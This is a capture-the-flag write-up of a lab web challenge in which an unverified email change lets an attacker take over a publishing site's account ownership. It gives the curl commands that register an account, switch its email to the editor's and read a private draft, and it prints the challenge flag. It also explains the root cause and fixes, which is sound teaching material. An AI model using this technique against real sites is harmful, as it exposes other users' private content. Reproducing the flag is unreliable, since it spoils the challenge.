# Graved — Email-Based Account Takeover & Broken Access Control

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** Broken Access Control / Account Identity Manipulation  
**Impact:** Unauthorized Access to Private Articles  
**Flag:** `WEBVERSE{38166e94530cab00fa1591acca52d136}`

---

## 1. Challenge Overview

Graved is a publishing platform called Narrative.

Users can create stories and choose whether to publish them publicly or keep them as private drafts.

The objective was to access another user's private draft without having legitimate ownership of that content.

The challenge description and application behavior suggested that the vulnerability might involve account identity and article ownership.

## 2. Reconnaissance

The homepage listed several public articles.

The article endpoints followed this structure:

```text
/article.php?id=1
/article.php?id=2
/article.php?id=3
/article.php?id=4
```

When I tried accessing article ID 5, the application returned:

```text
That story is private or does not exist.
```

This suggested that the article existed but was not accessible to my current account.

To understand how ownership worked, I registered an account and created public and private test stories.

Two messages provided important clues.

### Account Page

The `/account.php` page displayed:

```text
Everything published under <email>, including private drafts.
```

### Settings Page

The `/settings.php` page displayed:

```text
Your email is how we find your work across the site.
```

These messages suggested that the application used email addresses to associate articles with their owners.

## 3. Discovering the Editor's Email Address

The contact page identified the editor as:

```text
Gwen Marsh
```

However, her email address was protected using Cloudflare email obfuscation.

The HTML contained:

```html
data-cfemail="eb8e8f829f8499ab858a99998a9f829d8ec58e938a869b878e"
```

Cloudflare uses an XOR-based encoding scheme to obfuscate email addresses in HTML.

After decoding the value, I recovered:

```text
editor@narrative.example
```

This became important because the application appeared to use email addresses as article ownership identifiers.

## 4. Identifying the Vulnerability

Next, I inspected the account settings functionality.

The settings page allowed users to change their registered email address.

However, I identified several missing security controls:

- No verification of ownership of the new email address.
- No check preventing an email already associated with another account from being reused.
- No re-authentication requirement.

Since the application used email addresses to identify article ownership, changing my account email to the editor's email could cause the application to associate my session with the editor's content.

This represented an account identity manipulation vulnerability.

## 5. Exploitation

The exploitation involved three stages.

### Step 1 — Register a Normal Account

I created a regular account using:

```bash
curl -c cookies.txt \
  -d "name=AliceTester&email=alice@test123.com&password=Password123!" \
  "https://ec09cccc-8469-graved-e01e9.mystery-challenges.webverselabs-pro.com/register.php"
```

The session cookie was stored in `cookies.txt`.

### Step 2 — Change the Account Email

I submitted a settings request using the editor's email address:

```bash
curl -b cookies.txt \
  -d "name=AliceTester&email=editor@narrative.example" \
  "https://ec09cccc-8469-graved-e01e9.mystery-challenges.webverselabs-pro.com/settings.php"
```

The application accepted the email change without verifying ownership.

As a result, my account was now associated with:

```text
editor@narrative.example
```

### Step 3 — Access the Private Article

I then requested article ID 5:

```bash
curl -b cookies.txt \
"https://ec09cccc-8469-graved-e01e9.mystery-challenges.webverselabs-pro.com/article.php?id=5"
```

The application now treated the current session as the owner of the editor's content.

The previously inaccessible private article became available.

## 6. Retrieving the Flag

The account page also exposed Gwen's private draft:

```text
Ops notes (do not publish)
```

The article contained the challenge flag:

```text
WEBVERSE{38166e94530cab00fa1591acca52d136}
```

## 7. Root Cause

The application used a mutable email address as the ownership key for articles.

Changing an account's email address without verifying ownership or checking uniqueness allowed one user to assume another user's identity.

Conceptually, the vulnerable design resembled:

```php
$email = $_SESSION['email'];

$query = "SELECT * FROM articles WHERE owner_email = ?";
```

If the application allowed the current account's email to be changed to an existing user's email, the ownership lookup could return that user's private articles.

The core problem was using an unverified, mutable email address as the primary authorization identity.

## 8. Recommended Fix

### Use Immutable Internal User IDs

Associate articles with an internal user ID rather than an email address.

For example:

```sql
CREATE TABLE articles (
    id INTEGER PRIMARY KEY,
    owner_user_id INTEGER NOT NULL,
    title TEXT,
    content TEXT,
    visibility TEXT
);
```

The backend should retrieve articles using the authenticated user's immutable ID:

```sql
SELECT *
FROM articles
WHERE id = ?
AND owner_user_id = ?;
```

### Secure Email Changes

- Require verification of the new email address.
- Enforce unique email addresses at the database level.
- Require re-authentication for sensitive account changes.
- Do not change account identity until email verification succeeds.
- Invalidate or refresh relevant sessions after sensitive identity changes.

## 9. Key Takeaway

This challenge demonstrated how a seemingly harmless account settings feature can become an account takeover and authorization vulnerability.

Email addresses are useful identifiers, but they should not be treated as immutable proof of identity or ownership.

**Use stable internal user IDs for authorization, and verify ownership before accepting account identity changes.**

---

**Flag:** `WEBVERSE{38166e94530cab00fa1591acca52d136}`
